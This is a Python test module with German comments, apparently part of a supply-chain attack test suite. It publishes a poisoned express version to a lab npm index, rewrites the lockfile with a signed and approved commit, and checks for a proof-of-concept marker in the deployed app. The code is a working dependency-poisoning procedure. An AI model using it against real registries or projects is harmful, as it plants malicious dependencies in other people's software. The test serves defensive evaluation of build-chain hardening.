"""Grenztest GT1: nicht gemeldete bösartige Abhängigkeit an VG3.

Ein Angreifer legt eine bösartige Version von express im npm-Index ab
(ua-parser-js aus Sicht des nutzenden Projekts, xz-utils). Der Producer
übernimmt sie signiert ins Lockfile, der Authorizer gibt sie frei. Erwartet
wird auch für die gehärtete Kette vulnerable, da alle Prüfungen bestehen.
"""

import base64
import copy
import hashlib
import json
import uuid

import lib
from tests import torchtriton_dependency_confusion as tt  # Paket und Marker wiederverwenden

PKG = tt.PKG
TRIGGER = tt.TRIGGER
LOCKFILE = "package-lock.json"
COMMIT_MSG = f"chore(deps): {PKG} aktualisieren"


class Gt1UnreportedDependency(lib.AttackTest):
    META = {
        "id": "gt1-unreported-dependency",
        "title": "GT1 — nicht gemeldete bösartige Abhängigkeit, vom Producer übernommen",
        "vg": "VG3 (Externer Distributor -> Build-Plattform)",
        "capec": "CAPEC-560 (beim externen Distributor)",
        "stride": "Tampering",
        "assumption": "A3",
        "incident": "ua-parser-js, 2021 (Sicht des nutzenden Projekts); xz-utils, 2024",
    }

    # ---- Lebenszyklus ----------------------------------------------------- #
    def attack(self) -> None:
        self._publish()

        self.clone()
        self._before_sha = self.head_sha()  # Stand von main vor dem Angriff, für den Cleanup
        if (self.repo / LOCKFILE).exists():
            self._adopt_update()
        else:
            print("    -> kein Lockfile (Baseline): npm install löst die neue Version beim Build auf")

        # Regulärer Lauf der Kette
        self._chain_started = True
        self.run_chain()

    def probe(self) -> bool:
        nonce = uuid.uuid4().hex[:12]
        installed = self._installed_version()
        with self.deployed() as url:
            status, body = lib.http_get(f"{url}{TRIGGER}?n={nonce}")
            _, normal = lib.http_get(url + "/")
        reachable = status == 200 and body == "TORCHTRITON-POC:" + nonce
        camouflage = '"message":"demo-app"' in normal
        adopted = (f"über Lockfile übernommen (Commit {self._update_sha[:10]} signiert "
                   f"und freigegeben)" if getattr(self, "_update_sha", None)
                   else "beim Build aufgelöst (kein Lockfile)")
        if reachable:
            self.detail = (
                f"bösartiges {PKG}@{self._version} {adopted}, Marker bestätigt; "
                f"Tarnung {'intakt' if camouflage else 'GEBROCHEN'}; im Pod: {installed}"
            )
        else:
            self.detail = (
                f"Marker nicht erreichbar; im Pod: {installed}, "
                f"Angreifer-Version war {self._version}"
            )
        return reachable

    def cleanup(self) -> None:
        paths = getattr(self, "_uploaded_paths", [])
        if paths:
            with lib.npm_index(self.cfg) as index:
                for path in reversed(paths):
                    index.delete(path)
            print(f"    -> {PKG}@{self._version} aus dem npm-Index entfernt")
            paths.clear()
        before = getattr(self, "_before_sha", None)
        if before and getattr(self, "_update_sha", None) and self.remote_sha() != before:
            self.reset_remote(before)
            print(f"    -> {self.cfg['branch']} auf {before[:10]} zurückgesetzt")
        tag = getattr(self, "_tag", None)
        if tag:
            self.delete_remote_tag(tag)
            print(f"    -> Freigabe {tag[:20]}… entfernt")
        if getattr(self, "_chain_started", False):
            self.rebuild()

    # ---- Schritte --------------------------------------------------------- #
    def _publish(self) -> None:
        """Schritt 1: bösartige Version von express als neueste Version im
        npm-Index ablegen (Angreifer beim externen Distributor)."""
        packument = json.loads(tt._fetch(f"{tt.NPMJS}/{PKG}"))
        base = tt._highest_v4(packument)
        a, b, c = (int(x) for x in base.split("."))
        self._version = f"{a}.{b}.{c + 1}"
        tarball = tt._poison_tarball(
            tt._fetch(packument["versions"][base]["dist"]["tarball"]), self._version)
        tgz_path = f"/_t/{PKG}-{self._version}.tgz"
        self._tarball_url = self.index_url(tgz_path)
        self._integrity = "sha512-" + base64.b64encode(hashlib.sha512(tarball).digest()).decode()

        entry = copy.deepcopy(packument["versions"][base])
        entry["version"] = self._version
        entry["dist"] = {"tarball": self._tarball_url,
                         "shasum": hashlib.sha1(tarball).hexdigest(),
                         "integrity": self._integrity}
        packument["versions"][self._version] = entry
        packument["dist-tags"]["latest"] = self._version

        with lib.npm_index(self.cfg) as index:
            index.put(tgz_path, tarball)
            self._uploaded_paths = [tgz_path]
            index.put(f"/{PKG}", json.dumps(packument).encode())
            self._uploaded_paths.append(f"/{PKG}")
        print(f"    -> {PKG}@{self._version} im npm-Index veröffentlicht (Angreifer)")

    def _adopt_update(self) -> None:
        """Schritt 2: Producer übernimmt die neue Version ins Lockfile, signiert
        den Commit, der Authorizer gibt ihn frei."""
        lock = json.loads(self.read(LOCKFILE))
        entry = lock.get("packages", {}).get(f"node_modules/{PKG}")
        if entry is None:
            raise RuntimeError(f"{PKG} nicht im Lockfile gefunden")
        old = entry["version"]
        entry["version"] = self._version
        entry["resolved"] = self._tarball_url
        entry["integrity"] = self._integrity
        self.write(LOCKFILE, json.dumps(lock, indent=2) + "\n")

        self.commit_signed(COMMIT_MSG)
        self._update_sha = self.head_sha()
        try:
            self.git("push", "origin", f"HEAD:{self.cfg['branch']}")
        except lib.CommandError as exc:
            # Ein gültig signierter Commit des Producers muss angenommen werden.
            # Eine Ablehnung deutet auf einen Fehler im Aufbau hin, nicht auf Abwehr.
            raise RuntimeError(
                f"Signierter Commit des Producers abgelehnt, Aufbau prüfen: {lib.remote_reason(exc)}"
            ) from exc
        print(f"    -> Producer: {PKG} {old} -> {self._version} im Lockfile, "
              f"Commit {self._update_sha[:10]} signiert")
        self._tag = self.approve(self._update_sha)
        print(f"    -> Authorizer: Commit {self._update_sha[:10]} freigegeben")

    # ---- Helfer ----------------------------------------------------------- #
    def index_url(self, path: str) -> str:
        """Clusterinterne URL des Index, wie sie im Lockfile und im Paket steht."""
        c = self.cfg
        return f"http://{c['npm_service']}.{c['npm_namespace']}.svc.cluster.local:{c['npm_read_port']}{path}"

    def _installed_version(self) -> str:
        """Im laufenden Pod installierte express-Version (zur Einordnung im Report)."""
        out = lib.run(lib.kubectl(
            self.cfg, "exec", "-n", self.cfg["deploy_ns"],
            f"deployment/{self.cfg['deployment']}", "--",
            "node", "-p", "require('express/package.json').version",
        ), check=False).stdout.strip()
        return f"{PKG}@{out}" if out else "unbekannt"
